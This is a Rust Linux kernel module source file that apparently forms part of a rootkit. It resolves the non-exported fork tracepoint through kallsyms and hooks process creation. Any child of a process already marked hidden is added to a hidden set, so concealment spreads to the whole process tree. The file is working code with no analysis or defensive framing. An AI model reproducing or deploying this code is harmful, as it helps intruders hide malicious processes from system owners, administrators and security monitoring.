// SPDX-License-Identifier: GPL-2.0

#![allow(dead_code)]

use core::ffi::{c_int, c_uint, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::kallsyms;
use crate::state;

extern "C" {
    fn tracepoint_probe_register(tp: *mut c_void, probe: *mut c_void, data: *mut c_void) -> c_int;
    fn tracepoint_probe_unregister(tp: *mut c_void, probe: *mut c_void, data: *mut c_void);
    fn __task_pid_nr_ns(task: *const c_void, typ: c_uint, ns: *const c_void) -> c_int;
}

const PIDTYPE_PID: c_uint = 0;
const PIDTYPE_TGID: c_uint = 1;

static TP: AtomicUsize = AtomicUsize::new(0);

fn pid_of(task: *const c_void, typ: c_uint) -> usize {
    unsafe { __task_pid_nr_ns(task, typ, ptr::null()) as usize }
}

unsafe extern "C" fn on_fork(_data: *mut c_void, parent: *const c_void, child: *const c_void) {
    let ppid = pid_of(parent, PIDTYPE_PID);
    let ptgid = pid_of(parent, PIDTYPE_TGID);
    if state::is_hidden(ppid) || state::is_hidden(ptgid) {
        state::add(pid_of(child, PIDTYPE_PID));
        state::add(pid_of(child, PIDTYPE_TGID));
    }
}

pub fn install() -> Result<()> {
    let tp = kallsyms::resolve_sym(c_str!("__tracepoint_sched_process_fork")).ok_or(ENOENT)?;
    let probe = on_fork as *const () as *mut c_void;
    let ret = unsafe { tracepoint_probe_register(tp as *mut c_void, probe, ptr::null_mut()) };
    if ret != 0 {
        return Err(Error::from_errno(ret));
    }
    TP.store(tp as usize, Ordering::Relaxed);
    Ok(())
}

pub fn remove() {
    let tp = TP.swap(0, Ordering::Relaxed);
    if tp != 0 {
        let probe = on_fork as *const () as *mut c_void;
        unsafe { tracepoint_probe_unregister(tp as *mut c_void, probe, ptr::null_mut()) };
    }
}
